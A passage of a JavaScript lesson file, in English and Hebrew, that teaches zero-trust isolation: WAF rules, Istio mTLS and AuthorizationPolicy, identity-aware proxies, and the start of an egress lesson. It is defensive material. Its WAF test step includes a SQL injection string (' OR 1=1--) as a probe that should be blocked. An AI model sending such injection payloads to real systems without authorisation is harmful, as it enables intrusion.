      `<p>אמש פרצו לשירות reports. הוא רץ באותו subnet כמו checkout, על אותם nodes, וה-ledger מקבל חיבורים מה-subnet הזה על port 8080. לכן כשהתוקף שולח <code>POST /v1/transfers</code> מה-Pod של reports, כל קיר שבנית בשלבים הקודמים מסתכל על ה-packet, רואה כתובת מותרת ו-port מותר, ונותן לו לעבור.</p>
<p>כדי לעצור את הבקשה הזו, מישהו צריך לשאול מי קורא ומה הוא רוצה לעשות. זה הנושא של השלב הזה: מסננים בקצה, תעודות בין שירותים, וגישה לאנשים בלי VPN. בסוף תשלח את אותה בקשה עם הזהות הנכונה ועם הזהות הלא נכונה, ותקבל 201 ו-403.</p>`
    ),
    analogy: T(
      "L3/L4 isolation is a building where your key card opens floor 4. L7 and identity is the receptionist on floor 4 who checks your name against today's meeting list and lets you into room 412 only, only to read, not to move furniture. And mTLS means both of you show ID: you check that the receptionist really works there, and she checks you.",
      "בידוד ב-L3/L4 הוא בניין שבו כרטיס הכניסה שלך פותח את קומה 4. L7 וזהות זו פקידת הקבלה בקומה 4, שבודקת את השם שלך מול רשימת הפגישות של היום ומכניסה אותך רק לחדר 412, ורק לקרוא, לא להזיז רהיטים. ו-mTLS אומר ששניכם מציגים תעודה: אתה בודק שהיא באמת עובדת שם, והיא בודקת אותך."
    ),
    sections: [
      {
        h: T("Why IPs are not enough", "למה כתובות IP לא מספיקות"),
        body: T(
          `<p>Almost everything in steps 1 to 4 decides on addresses and ports. That breaks down in three ways.</p>
<p>The first is <strong>shared sources</strong>. When 30 services run behind one node IP or one NAT IP, "allow 10.20.16.0/20" allows all 30, including the one that got compromised. The second is <strong>same port, different danger</strong>: <code>GET /v1/balances</code> and <code>POST /v1/transfers</code> are both TCP 8080, and L4 can't tell them apart. The third is a <strong>trusted network with an untrusted request</strong>: an SSRF bug makes your own frontend send requests on the attacker's behalf, from an allowed IP.</p>
<p>L7 isolation asks two questions about every request. <strong>Who are you?</strong> is authentication, answered with a certificate or a token. <strong>May you do this?</strong> is authorization, a policy on identity, method and path.</p>
<p>This is the core of <strong>zero trust</strong> (NIST SP 800-207): network location grants nothing by itself, and every request is authenticated and authorized. You keep the network walls from steps 1 to 5. Zero trust adds a check that doesn't care where the packet came from.</p>
<p>Requests arrive from three kinds of callers: users on the internet, other services, and your own engineers. We'll take them in that order.</p>`,
          `<p>כמעט כל מה שבשלבים 1 עד 4 מחליט לפי כתובות ו-ports. זה נשבר בשלוש דרכים.</p>
<p>הדרך הראשונה היא <strong>מקורות משותפים</strong>. כש-30 שירותים רצים מאחורי IP אחד של node או IP אחד של NAT, החוק "לאפשר 10.20.16.0/20" מאפשר את כל ה-30, כולל זה שנפרץ. השנייה היא <strong>אותו port, סכנה שונה</strong>: גם <code>GET /v1/balances</code> וגם <code>POST /v1/transfers</code> הם TCP 8080, ו-L4 לא יודע להבדיל ביניהם. השלישית היא <strong>רשת מהימנה עם בקשה לא מהימנה</strong>: באג SSRF גורם ל-frontend שלך לשלוח בקשות בשם התוקף, מכתובת IP מותרת.</p>
<p>בידוד ב-L7 שואל שתי שאלות על כל בקשה. <strong>מי אתה?</strong> זה authentication, והתשובה היא תעודה או טוקן. <strong>מותר לך לעשות את זה?</strong> זה authorization, כלומר policy לפי זהות, method ו-path.</p>
<p>זה הלב של <strong>zero trust</strong> (מסמך NIST SP 800-207): מיקום ברשת לא נותן כלום בפני עצמו, וכל בקשה עוברת אימות והרשאה. את קירות הרשת משלבים 1 עד 5 משאירים. ה-zero trust מוסיף בדיקה שלא אכפת לה מאיפה ה-packet הגיע.</p>
<p>בקשות מגיעות משלושה סוגים של קוראים: משתמשים באינטרנט, שירותים אחרים, והמהנדסים שלך. נעבור עליהם בסדר הזה.</p>`
        )
      },
      {
        h: T("At the edge: WAF and API gateway", "בקצה: WAF ו-API gateway"),
        body: T(
          `<p>Traffic from users, called north-south, passes two L7 filters before it reaches any service. They look similar from the outside and do different jobs.</p>
<p>A <strong>WAF</strong> (AWS WAF, Azure WAF on Front Door / Application Gateway, Cloud Armor, Cloudflare) looks for requests that are bad for anyone. It has managed rule sets for OWASP-style attacks (SQL injection, XSS, known bad inputs), rate-based rules, and geo and IP reputation. It blocks <em>bad requests</em>, but it doesn't know your business rules.</p>
<p>An <strong>API gateway</strong> (Kong, Envoy Gateway, AWS API Gateway, Apigee) knows who may call what. It authenticates the caller (JWT/OIDC, API keys, mTLS for partners), enforces scopes and quotas per route, and is the <strong>only</strong> public entry to internal APIs. Internal services are never exposed directly.</p>
<p>Here is a typical WAF rule, a rate limit on login. Look for three things: the limit, the path it covers, and the action:</p>
<pre># AWS WAF rule (excerpt): rate limit login to 100 requests / 5 min per IP
{ "Name": "login-rate", "Priority": 10,
  "Statement": { "RateBasedStatement": { "Limit": 100, "EvaluationWindowSec": 300,
    "AggregateKeyType": "IP",
    "ScopeDownStatement": { "ByteMatchStatement": {
      "FieldToMatch": { "UriPath": {} }, "PositionalConstraint": "STARTS_WITH",
      "SearchString": "/api/login",
      "TextTransformations": [{ "Priority": 0, "Type": "NONE" }] } } } },
  "Action": { "Block": {} },
  "VisibilityConfig": { "SampledRequestsEnabled": true,
    "CloudWatchMetricsEnabled": true, "MetricName": "login-rate" } }</pre>
<p>One IP address can send up to 100 requests to paths that start with <code>/api/login</code> in five minutes. After that it's blocked. The rest of the site isn't affected, because <code>ScopeDownStatement</code> narrows the count to login.</p>
<blockquote>⚠️ Production tip: start every new WAF rule in <strong>Count</strong> mode for a few days and look at what it would have blocked. Managed rules flag real traffic surprisingly often (large JSON bodies, base64 uploads), and a WAF that blocks your checkout is an outage you caused yourself.</blockquote>
<p>The edge doesn't help with our break-in, though. The attacker is already inside, in the reports Pod, and that request never passes the WAF.</p>`,
          `<p>תעבורה ממשתמשים, שנקראת north-south, עוברת שני מסננים של L7 לפני שהיא מגיעה לשירות כלשהו. מבחוץ הם נראים דומים, אבל התפקידים שלהם שונים.</p>
<p>ה-<strong>WAF</strong> (למשל AWS WAF, Azure WAF על Front Door או Application Gateway, Cloud Armor או Cloudflare) מחפש בקשות שהן רעות לכל אחד. יש לו סטים מנוהלים של חוקים נגד התקפות בסגנון OWASP (SQL injection, XSS, קלטים זדוניים מוכרים), חוקי rate, ו-reputation לפי מדינה ו-IP. הוא חוסם <em>בקשות רעות</em>, אבל הוא לא מכיר את החוקים העסקיים שלך.</p>
<p>ה-<strong>API gateway</strong> (למשל Kong, Envoy Gateway, AWS API Gateway או Apigee) יודע למי מותר לקרוא למה. הוא מאמת את ה-caller (עם JWT/OIDC, עם API keys, או עם mTLS לשותפים), אוכף scopes ו-quotas לכל route, והוא הכניסה הציבורית <strong>היחידה</strong> ל-APIs פנימיים. שירותים פנימיים אף פעם לא חשופים ישירות.</p>
<p>הנה חוק WAF טיפוסי, הגבלת קצב על login. חפש שלושה דברים: המגבלה, ה-path שהיא חלה עליו, והפעולה:</p>
<pre># AWS WAF rule (excerpt): rate limit login to 100 requests / 5 min per IP
{ "Name": "login-rate", "Priority": 10,
  "Statement": { "RateBasedStatement": { "Limit": 100, "EvaluationWindowSec": 300,
    "AggregateKeyType": "IP",
    "ScopeDownStatement": { "ByteMatchStatement": {
      "FieldToMatch": { "UriPath": {} }, "PositionalConstraint": "STARTS_WITH",
      "SearchString": "/api/login",
      "TextTransformations": [{ "Priority": 0, "Type": "NONE" }] } } } },
  "Action": { "Block": {} },
  "VisibilityConfig": { "SampledRequestsEnabled": true,
    "CloudWatchMetricsEnabled": true, "MetricName": "login-rate" } }</pre>
<p>כתובת IP אחת יכולה לשלוח עד 100 בקשות ל-paths שמתחילים ב-<code>/api/login</code> בחמש דקות. אחרי זה היא נחסמת. שאר האתר לא מושפע, כי <code>ScopeDownStatement</code> מצמצם את הספירה ל-login.</p>
<blockquote>⚠️ טיפ לפרודקשן: כל חוק WAF חדש מתחיל במצב <strong>Count</strong> לכמה ימים, ומסתכלים מה הוא היה חוסם. חוקים מנוהלים מסמנים תעבורה אמיתית לעתים קרובות באופן מפתיע (גופי JSON גדולים, העלאות ב-base64), ו-WAF שחוסם את ה-checkout שלך הוא השבתה שגרמת לעצמך.</blockquote>
<p>אבל הקצה לא עוזר נגד הפריצה שלנו. התוקף כבר בפנים, ב-Pod של reports, והבקשה הזו אף פעם לא עוברת ב-WAF.</p>`
        )
      },
      {
        h: T("Inside: a certificate for every service (mTLS, SPIFFE)", "בפנים: תעודה לכל שירות (mTLS ו-SPIFFE)"),
        body: T(
          `<p>Between services (east-west traffic), we need each caller to prove who it is. A service mesh does that by giving every workload a certificate. The identity in it is a <strong>SPIFFE ID</strong>, derived from the workload's Kubernetes service account: <code>spiffe://cluster.local/ns/checkout/sa/api</code>. Certificates are short-lived (Istio's default is 24 hours) and rotated automatically. With mTLS, both sides of every connection prove their identity this way, and the traffic is encrypted.</p>
<p>The configuration has three parts, and they mirror what you did with NetworkPolicy: require the identity, deny everything, then open exactly one call:</p>
<pre># 1. Require mTLS for the whole namespace (reject plaintext)
apiVersion: security.istio.io/v1
kind: PeerAuthentication
metadata: { name: default, namespace: payments }
spec:
  mtls: { mode: STRICT }
---
# 2. Default deny for the namespace: an ALLOW policy with no rules matches nothing
apiVersion: security.istio.io/v1
kind: AuthorizationPolicy
metadata: { name: allow-nothing, namespace: payments }
spec: {}
---
# 3. Exactly one caller, exactly one operation
apiVersion: security.istio.io/v1
kind: AuthorizationPolicy
metadata: { name: ledger-entries, namespace: payments }
spec:
  selector: { matchLabels: { app: ledger } }
  action: ALLOW
  rules:
  - from: [{ source: { principals: ["cluster.local/ns/checkout/sa/api"] } }]
    to:   [{ operation: { methods: ["POST"], paths: ["/v1/entries"] } }]</pre>
<p>Note what's <em>not</em> in the last policy: no IPs, no CIDRs. If checkout moves to another node, scales to 50 replicas or gets a new IP range, the policy stays correct. And the compromised <code>reports</code> service holds the wrong certificate, so it gets denied even though it sits in an allowed subnet.</p>
<p>When several policies apply, Istio evaluates them by action: <code>CUSTOM</code> (external authorization) first, then <code>DENY</code>, then <code>ALLOW</code>. In <strong>ambient mode</strong>, where Istio runs without sidecars, a proxy on each node called ztunnel enforces the L4 identity policy. L7 rules (methods, paths) need one more component, a <strong>waypoint</strong> proxy for that namespace or service.</p>
<p>Services now have identities. What about the people who need to open an internal dashboard?</p>`,
          `<p>בין שירותים (תעבורת east-west), כל קורא צריך להוכיח מי הוא. ה-service mesh עושה את זה: הוא נותן לכל workload תעודה. הזהות שבתוכה היא <strong>SPIFFE ID</strong>, שנגזר מה-service account של ה-workload ב-Kubernetes: <code>spiffe://cluster.local/ns/checkout/sa/api</code>. התעודות קצרות-חיים (ברירת המחדל ב-Istio היא 24 שעות) ומתחלפות אוטומטית. עם mTLS, שני הצדדים של כל חיבור מוכיחים ככה את הזהות שלהם, והתעבורה מוצפנת.</p>
<p>בקונפיגורציה יש שלושה חלקים, והם מזכירים את מה שעשית עם NetworkPolicy: לדרוש זהות, לחסום הכול, ואז לפתוח בדיוק קריאה אחת:</p>
<pre># 1. Require mTLS for the whole namespace (reject plaintext)
apiVersion: security.istio.io/v1
kind: PeerAuthentication
metadata: { name: default, namespace: payments }
spec:
  mtls: { mode: STRICT }
---
# 2. Default deny for the namespace: an ALLOW policy with no rules matches nothing
apiVersion: security.istio.io/v1
kind: AuthorizationPolicy
metadata: { name: allow-nothing, namespace: payments }
spec: {}
---
# 3. Exactly one caller, exactly one operation
apiVersion: security.istio.io/v1
kind: AuthorizationPolicy
metadata: { name: ledger-entries, namespace: payments }
spec:
  selector: { matchLabels: { app: ledger } }
  action: ALLOW
  rules:
  - from: [{ source: { principals: ["cluster.local/ns/checkout/sa/api"] } }]
    to:   [{ operation: { methods: ["POST"], paths: ["/v1/entries"] } }]</pre>
<p>שים לב מה <em>לא</em> נמצא ב-policy האחרון: אין כתובות IP, אין CIDRs. אם checkout עובר ל-node אחר, גדל ל-50 replicas או מקבל טווח IP חדש, ה-policy נשאר נכון. ולשירות <code>reports</code> שנפרץ יש את התעודה הלא נכונה, ולכן הוא נדחה למרות שהוא יושב ב-subnet מותר.</p>
<p>כשכמה policies חלים ביחד, Istio בודק אותם לפי סוג הפעולה: קודם <code>CUSTOM</code> (הרשאה חיצונית), אחר כך <code>DENY</code>, ואז <code>ALLOW</code>. ב-<strong>ambient mode</strong>, שבו Istio רץ בלי sidecars, מי שאוכף את ה-policy של זהות ב-L4 הוא proxy על כל node, שנקרא ztunnel. חוקי L7 (לפי method או path) צריכים עוד רכיב, proxy מסוג <strong>waypoint</strong> ל-namespace או לשירות.</p>
<p>עכשיו לשירותים יש זהות. ומה עם האנשים שצריכים לפתוח dashboard פנימי?</p>`
        )
      },
      {
        h: T("Humans: identity-aware proxies instead of VPNs", "בני אדם: identity-aware proxies במקום VPN"),
        body: T(
          `<p>The classic answer is a VPN, and it drops an engineer's laptop <em>into</em> the network: once connected, everything routable is reachable. That's the castle-and-moat model that zero trust replaces. One stolen laptop has the same reach as one compromised server.</p>
<p>An <strong>identity-aware proxy</strong> (Google Cloud IAP, Cloudflare Access, Microsoft Entra application proxy, Teleport, Pomerium) sits in front of each internal app instead, and decides per request:</p>
<ul>
<li>who you are (SSO + MFA),</li>
<li>from what device (managed, patched, disk encrypted),</li>
<li>whether you may open <em>this</em> app (group membership, time-bound access).</li>
</ul>
<p>The app itself has no public exposure; only the proxy can reach it. The same idea covers SSH and databases, with <code>gcloud compute ssh vm-1 --tunnel-through-iap</code>, AWS SSM Session Manager or Teleport. Nobody needs a network-level path into prod, and every session is tied to a person and logged.</p>
<blockquote>💡 Real world: Google's BeyondCorp papers describe moving all employees off the privileged corporate network so internal apps are reached the same way from the office and from a café. The network location stopped mattering; the device and the user started to.</blockquote>
<p>Users, services and people all have a check now. Let's see it refuse someone.</p>`,
          `<p>התשובה הקלאסית היא VPN, והוא מכניס את הלפטופ של המהנדס <em>לתוך</em> הרשת: ברגע שהתחברת, כל מה שיש אליו route נגיש. זה מודל הטירה והחפיר ש-zero trust מחליף. לפטופ גנוב אחד מגיע רחוק כמו שרת פרוץ אחד.</p>
<p>במקום זה, <strong>identity-aware proxy</strong> (למשל Google Cloud IAP, Cloudflare Access, Microsoft Entra application proxy, Teleport או Pomerium) יושב לפני כל אפליקציה פנימית, ומחליט על כל בקשה:</p>
<ul>
<li>מי אתה (SSO עם MFA),</li>
<li>מאיזה מכשיר (מנוהל, מעודכן, עם דיסק מוצפן),</li>
<li>האם מותר לך לפתוח את האפליקציה <em>הזו</em> (חברות בקבוצה, גישה מוגבלת בזמן).</li>
</ul>
<p>לאפליקציה עצמה אין חשיפה ציבורית; רק ה-proxy מגיע אליה. אותו רעיון מכסה גם SSH ומסדי נתונים, עם <code>gcloud compute ssh vm-1 --tunnel-through-iap</code>, עם AWS SSM Session Manager או עם Teleport. אף אחד לא צריך מסלול ברמת הרשת לתוך prod, וכל session קשור לאדם ונרשם ללוג.</p>
<blockquote>💡 מהשטח: המאמרים של Google על BeyondCorp מתארים איך הוציאו את כל העובדים מהרשת הארגונית המועדפת, כך שמגיעים לאפליקציות פנימיות באותה דרך מהמשרד ומבית קפה. המיקום ברשת הפסיק להיות חשוב; המכשיר והמשתמש התחילו להיות חשובים.</blockquote>
<p>עכשיו יש בדיקה למשתמשים, לשירותים ולאנשים. בוא נראה אותה מסרבת למישהו.</p>`
        )
      },
      {
        h: T("Prove it: the right identity gets 200, everyone else 403", "להוכיח שזה עובד: הזהות הנכונה מקבלת 200, כל השאר 403"),
        body: T(
          `<p>L7 tests have a nice property: denials are explicit, so you can assert on the exact response instead of waiting for a timeout. Four calls go to the same ledger. Between them only the caller or the operation changes:</p>
<pre># allowed identity: from a checkout pod (sa/api)                       MUST SUCCEED
$ kubectl exec -n checkout deploy/api -c api -- \\
    curl -s -o /dev/null -w '%{http_code}\\n' -X POST http://ledger.payments:8080/v1/entries
201

# right identity, wrong operation                                       MUST FAIL
$ kubectl exec -n checkout deploy/api -c api -- \\
    curl -s -w '\\n%{http_code}\\n' -X DELETE http://ledger.payments:8080/v1/entries/42
RBAC: access denied
403

# wrong identity: from reports                                          MUST FAIL
$ kubectl exec -n reports deploy/reports -- \\
    curl -s -w '\\n%{http_code}\\n' -X POST http://ledger.payments:8080/v1/entries
RBAC: access denied
403

# plaintext from a pod outside the mesh (no sidecar / not enrolled)     MUST FAIL
$ kubectl run nomesh -n default --rm -it --restart=Never --image=curlimages/curl -- \\
    curl -s -m 3 http://ledger.payments:8080/v1/entries
curl: (56) Recv failure: Connection reset by peer      # STRICT mTLS rejected plaintext</pre>
<p>Only the first one got through. The second had the right identity and the wrong operation, and the third had the wrong identity: that's the reports Pod from last night. The fourth came without any certificate, and strict mTLS cut the connection before HTTP even started, which is why there is no status code.</p>
<p><code>RBAC: access denied</code> is the response Envoy returns when an Istio AuthorizationPolicy denies a request. After the behavior, confirm the config: <code>istioctl x authz check deploy/ledger -n payments</code> lists the policies applied to that workload.</p>
<p>At the edge, test the WAF the same way. A request with <code>' OR 1=1--</code> in a query parameter must get the WAF's 403, and the sampled requests in the WAF console must show which rule matched.</p>
<p>So the wall that stops the opening attack is the one that asks for a certificate. Remember that a network location is not an identity, that policy should name identities and operations, and that the network walls stay underneath in case this one has a hole. To run a mesh for real, continue to <a href="#/lesson/istio-in-production">Istio in production</a>.</p>
<p>The attacker in the reports Pod still has one move left. If they can't go sideways, they can try to go out, and <a href="#/lesson/iso-7-egress">step 7, egress</a> closes that.</p>`,
          `<p>לבדיקות L7 יש תכונה נחמדה: הדחיות מפורשות, אז אפשר לבדוק את התשובה המדויקת במקום לחכות ל-timeout. כאן יש ארבע קריאות לאותו ledger. ביניהן משתנים רק הקורא או הפעולה:</p>
<pre># allowed identity: from a checkout pod (sa/api)                       MUST SUCCEED
$ kubectl exec -n checkout deploy/api -c api -- \\
    curl -s -o /dev/null -w '%{http_code}\\n' -X POST http://ledger.payments:8080/v1/entries
201

# right identity, wrong operation                                       MUST FAIL
$ kubectl exec -n checkout deploy/api -c api -- \\
    curl -s -w '\\n%{http_code}\\n' -X DELETE http://ledger.payments:8080/v1/entries/42
RBAC: access denied
403

# wrong identity: from reports                                          MUST FAIL
$ kubectl exec -n reports deploy/reports -- \\
    curl -s -w '\\n%{http_code}\\n' -X POST http://ledger.payments:8080/v1/entries
RBAC: access denied
403

# plaintext from a pod outside the mesh (no sidecar / not enrolled)     MUST FAIL
$ kubectl run nomesh -n default --rm -it --restart=Never --image=curlimages/curl -- \\
    curl -s -m 3 http://ledger.payments:8080/v1/entries
curl: (56) Recv failure: Connection reset by peer      # STRICT mTLS rejected plaintext</pre>
<p>רק הראשונה עברה. לשנייה הייתה הזהות הנכונה והפעולה הלא נכונה, ולשלישית הזהות הלא נכונה: זה ה-Pod של reports מאמש. הרביעית הגיעה בלי שום תעודה, ו-mTLS במצב STRICT ניתק את החיבור עוד לפני ש-HTTP התחיל, ולכן אין status code.</p>
<p>התשובה <code>RBAC: access denied</code> היא מה ש-Envoy מחזיר כש-AuthorizationPolicy של Istio דוחה בקשה. אחרי ההתנהגות, מוודאים את הקונפיגורציה: <code>istioctl x authz check deploy/ledger -n payments</code> מציג את ה-policies שחלים על ה-workload הזה.</p>
<p>בקצה, בודקים את ה-WAF באותה דרך. בקשה עם <code>' OR 1=1--</code> בפרמטר של ה-query חייבת לקבל את ה-403 של ה-WAF, וה-sampled requests בקונסול של ה-WAF צריכים להראות איזה חוק תפס.</p>
<p>אז הקיר שעוצר את ההתקפה מהפתיחה הוא זה שמבקש תעודה. זכור שמיקום ברשת הוא לא זהות, ש-policy צריך לדבר על זהויות ועל פעולות, ושקירות הרשת נשארים מתחת למקרה שיש חור בקיר הזה. כדי להריץ mesh באמת, המשך ל<a href="#/lesson/istio-in-production">שיעור על Istio בפרודקשן</a>.</p>
<p>לתוקף ב-Pod של reports נשאר עוד מהלך אחד. אם הוא לא יכול לזוז הצידה, הוא ינסה לצאת החוצה, ואת זה סוגר <a href="#/lesson/iso-7-egress">שלב 7, על egress</a>.</p>`
        )
      }
    ],
    diagram: `  user --HTTPS--> [WAF] --> [API gateway: JWT, scopes, quotas] --> [checkout]
  engineer --SSO+MFA+device--> [identity-aware proxy] --> internal app (no VPN)

  [checkout  sa/api ] ==mTLS, cert spiffe://cluster.local/ns/checkout/sa/api==> [ledger]
                                     AuthorizationPolicy: ALLOW POST /v1/entries
  [reports sa/reports] ==mTLS==> [ledger]  -> 403 RBAC: access denied
  [no-mesh pod] --plaintext--> [ledger]    -> reset (PeerAuthentication STRICT)`,
    handsOn: [
      { cmd: "kubectl get peerauthentication,authorizationpolicy -A", what: T("Inventory mesh security config. A namespace with no PeerAuthentication may still accept plaintext (PERMISSIVE is the default).", "מלאי של קונפיגורציית האבטחה של ה-mesh. Namespace בלי PeerAuthentication עשוי עדיין לקבל plaintext (PERMISSIVE הוא ברירת המחדל).") },
      { cmd: "istioctl x authz check deploy/ledger -n payments", what: T("Show the authorization policies Envoy actually applies to this workload, in evaluation order.", "להציג את ה-authorization policies ש-Envoy באמת מחיל על ה-workload הזה, לפי סדר הבדיקה.") },
      { cmd: "kubectl exec -n reports deploy/reports -- curl -s -w '\\n%{http_code}\\n' -X POST http://ledger.payments:8080/v1/entries", what: T("Call from the wrong identity: expect 'RBAC: access denied' and 403.", "קריאה מהזהות הלא נכונה: מצפים ל-'RBAC: access denied' ול-403.") },
      { cmd: "istioctl proxy-config secret deploy/checkout-api -n checkout -o json | grep -o 'spiffe://[^\"]*' | sort -u", what: T("See the SPIFFE identity in the workload's certificate. An AuthorizationPolicy references the same identity without the spiffe:// prefix.", "לראות את זהות ה-SPIFFE בתעודה של ה-workload. ב-AuthorizationPolicy כותבים את אותה זהות בלי הקידומת <code>spiffe://</code>.") }
    ],
    mnemonic: T(
      "\"Who, what, prove it\": mTLS tells you who, AuthorizationPolicy decides what, and a 403 with 'RBAC: access denied' proves it. Edge: WAF filters bad requests, gateway filters bad callers.",
      "\"מי, מה, תוכיח\": mTLS אומר מי, AuthorizationPolicy מחליט מה, ו-403 עם 'RBAC: access denied' מוכיח. בקצה: WAF מסנן בקשות רעות, gateway מסנן callers רעים."
    ),
    pitfalls: [
      T("Leaving mTLS in PERMISSIVE mode forever after migration. Plaintext callers (or attackers) bypass identity checks entirely.", "להשאיר mTLS במצב PERMISSIVE לתמיד אחרי המיגרציה. Callers ב-plaintext (או תוקפים) עוקפים לגמרי את בדיקות הזהות."),
      T("Writing a DENY policy and assuming everything else is denied. Without an ALLOW policy on the workload, everything not explicitly denied is allowed.", "לכתוב DENY policy ולהניח שכל השאר חסום. בלי ALLOW policy על ה-workload, כל מה שלא נחסם במפורש מותר."),
      T("In Istio ambient mode, writing L7 rules (paths, methods) without deploying a waypoint: ztunnel only enforces L4, so the L7 parts don't take effect as you expect.", "ב-ambient mode של Istio, לכתוב חוקי L7 (paths, methods) בלי לפרוס waypoint: ה-ztunnel אוכף רק L4, אז החלקים של L7 לא עובדים כמו שאתה מצפה."),
      T("Turning a WAF managed rule set straight to Block in production, without a Count period.", "להעביר סט חוקים מנוהל של WAF ישר ל-Block בפרודקשן, בלי תקופת Count.")
    ],
    interview: [
      {
        q: T("Your NetworkPolicy already allows only checkout to reach ledger:8080. Why add a mesh AuthorizationPolicy?", "ה-NetworkPolicy שלך כבר מאפשרת רק ל-checkout להגיע ל-ledger:8080. למה להוסיף AuthorizationPolicy של mesh?"),
        a: T("NetworkPolicy decides on labels and IPs at L4; it can't distinguish GET from POST, and it trusts any Pod that carries the right label. AuthorizationPolicy decides on a cryptographic identity proven by mTLS and on method/path, and the traffic is encrypted. They fail independently: a mislabeled Pod passes NetworkPolicy but not mTLS identity, and a CNI bug doesn't disable mesh authz.", "NetworkPolicy מחליטה לפי labels ו-IPs ב-L4; היא לא יודעת להבדיל בין GET ל-POST, והיא סומכת על כל Pod שנושא את ה-label הנכון. AuthorizationPolicy מחליט לפי זהות קריפטוגרפית שהוכחה עם mTLS ולפי method ו-path, והתעבורה מוצפנת. הם נכשלים באופן בלתי תלוי: Pod עם label שגוי עובר את ה-NetworkPolicy אבל לא את זהות ה-mTLS, ובאג ב-CNI לא מכבה את ה-authz של ה-mesh.")
      },
      {
        q: T("How would you replace the corporate VPN for internal tools?", "איך היית מחליף את ה-VPN הארגוני לכלים פנימיים?"),
        a: T("Put each internal app behind an identity-aware proxy (IAP, Cloudflare Access, Teleport) that checks SSO with MFA, device posture and group membership per request; remove the apps' direct network exposure; use SSM/IAP tunnels for SSH and DB access with session logging; migrate app by app and keep the VPN only for a shrinking set of legacy systems.", "לשים כל אפליקציה פנימית מאחורי identity-aware proxy (IAP, Cloudflare Access, Teleport) שבודק SSO עם MFA, מצב המכשיר וחברות בקבוצה בכל בקשה; להסיר את החשיפה הישירה של האפליקציות לרשת; להשתמש ב-tunnels של SSM או IAP ל-SSH ולגישה ל-DB, עם תיעוד של ה-sessions; לעבור אפליקציה אחרי אפליקציה, ולהשאיר את ה-VPN רק לקבוצה שהולכת וקטנה של מערכות legacy.")
      }
    ],
    quiz: [
      {
        q: T("What does an Istio AuthorizationPolicy with `spec: {}` in a namespace do?", "מה עושה AuthorizationPolicy של Istio עם `spec: {}` ב-namespace?"),
        options: [T("Allows everything", "מאפשר הכול"), T("Denies all requests to workloads in the namespace (ALLOW with no rules matches nothing)", "חוסם את כל הבקשות ל-workloads ב-namespace (ALLOW בלי חוקים לא תופס כלום)"), T("Nothing, it's ignored", "כלום, מתעלמים ממנו"), T("Enables mTLS", "מפעיל mTLS")],
        answer: 1,
        explain: T("The default action is ALLOW; with no rules, no request matches, so with an ALLOW policy present everything else is denied.", "פעולת ברירת המחדל היא ALLOW; בלי חוקים, אף בקשה לא תופסת, וכשיש ALLOW policy כל השאר נחסם.")
      },
      {
        q: T("A call from the reports service to ledger returns 403 'RBAC: access denied'. Which layer denied it?", "קריאה משירות ה-reports ל-ledger מחזירה 403 'RBAC: access denied'. איזו שכבה דחתה?"),
        options: [T("A security group", "Security group"), T("Kubernetes RBAC on the API server", "RBAC של Kubernetes ב-API server"), T("The mesh proxy enforcing an AuthorizationPolicy", "ה-proxy של ה-mesh שאוכף AuthorizationPolicy"), T("The WAF", "ה-WAF")],
        answer: 2,
        explain: T("That body comes from Envoy's RBAC filter, which Istio configures from AuthorizationPolicy. It's unrelated to Kubernetes API RBAC despite the name.", "הגוף הזה מגיע מ-RBAC filter של Envoy, ש-Istio מגדיר מתוך AuthorizationPolicy. אין לו קשר ל-RBAC של ה-API של Kubernetes, למרות השם.")
      },
      {
        q: T("Which policy reference survives scaling, rescheduling and IP changes best?", "איזו הפניה ב-policy שורדת הכי טוב scaling, תזמון מחדש ושינויי IP?"),
        options: [T("A /32 pod IP", "IP של Pod בתור /32"), T("The node subnet CIDR", "ה-CIDR של ה-subnet של ה-nodes"), T("A SPIFFE identity like cluster.local/ns/checkout/sa/api", "זהות SPIFFE כמו cluster.local/ns/checkout/sa/api"), T("The NAT gateway IP", "ה-IP של ה-NAT gateway")],
        answer: 2,
        explain: T("Identity comes from the service account and is proven by the certificate, independent of where or how many replicas run.", "הזהות מגיעה מה-service account ומוכחת על ידי התעודה, בלי קשר לאיפה או לכמה replicas רצים.")
      }
    ],
    related: ["istio-in-production", "staff-service-mesh", "staff-zero-trust-secrets", "arch-api-gateway", "net-http-tls", "iso-4-k8s-networkpolicy"]
  });

  // ------------------------------------------------------------------ iso-7: egress
  INFRA.lessons.push({
    id: "iso-7-egress",
    track: "networking",
    order: 147,
    icon: "📤",
    level: 3,
    minutes: 15,
    title: T("Isolation step 7: egress control (allowlists, DNS firewall, exfiltration, metadata)", "בידוד שלב 7: בקרת egress (allowlists, DNS firewall, הוצאת מידע, metadata)"),
    tldr: T(
      "Attackers need to get out: to download tools, call their command server and ship your data. Route all outbound traffic through one controlled exit (egress firewall or proxy with an FQDN allowlist), filter DNS too because DNS itself can carry data out, and block the cloud metadata endpoint 169.254.169.254 from workloads that don't need it.",
      "תוקפים צריכים לצאת החוצה: להוריד כלים, להתקשר לשרת הפיקוד שלהם ולשלוח את ה-data שלך. מנתבים את כל התעבורה היוצאת דרך יציאה אחת מבוקרת (egress firewall או proxy עם allowlist של FQDNs), מסננים גם DNS כי ה-DNS עצמו יכול להוציא data, וחוסמים את ה-metadata endpoint של הענן 169.254.169.254 ל-workloads שלא צריכים אותו."
    ),
    intro: T(
      `<p>An application Pod has been compromised. You find out from the firewall log, and at first the news is good: the attacker tried the database, the ledger and the neighboring namespaces, and hit a wall every time. Then you notice the other direction. Every 60 seconds the Pod opens an HTTPS connection to a domain nobody on the team knows, and it has been doing that for two weeks.</p>
<p>The walls so far control who gets in and who moves sideways. This step is about the way out. You'll learn to send all outbound traffic through one exit with a list of names, to close the side door called DNS, and to protect the address that hands out cloud credentials to anyone who asks.</p>`,
      `<p>אחד ה-Pod-ים של האפליקציה נפרץ. אתה מגלה את זה בלוג של ה-firewall, ובהתחלה החדשות טובות: התוקף ניסה את ה-DB, את ה-ledger ואת ה-namespaces השכנים, ובכל פעם נתקע בקיר. ואז אתה שם לב לכיוון השני. כל 60 שניות ה-Pod פותח חיבור HTTPS ל-domain שאף אחד בצוות לא מכיר, וזה קורה כבר שבועיים.</p>
<p>הקירות עד עכשיו קובעים מי נכנס ומי זז הצידה. השלב הזה עוסק בדרך החוצה. תלמד לשלוח את כל התעבורה היוצאת דרך יציאה אחת עם רשימת שמות, לסגור את דלת הצד שנקראת DNS, ולהגן על הכתובת שמחלקת credentials של הענן לכל מי שמבקש.</p>`
    ),
    analogy: T(
      "Most buildings check badges at the entrance and let anyone walk out carrying anything. Egress control is the guard at the exit who checks the delivery list: this truck may go to the bank and to the post office, nowhere else, and every box is logged. DNS exfiltration is someone reading secrets aloud through the lobby intercom; the metadata endpoint is the master key hanging on a hook inside every office.",
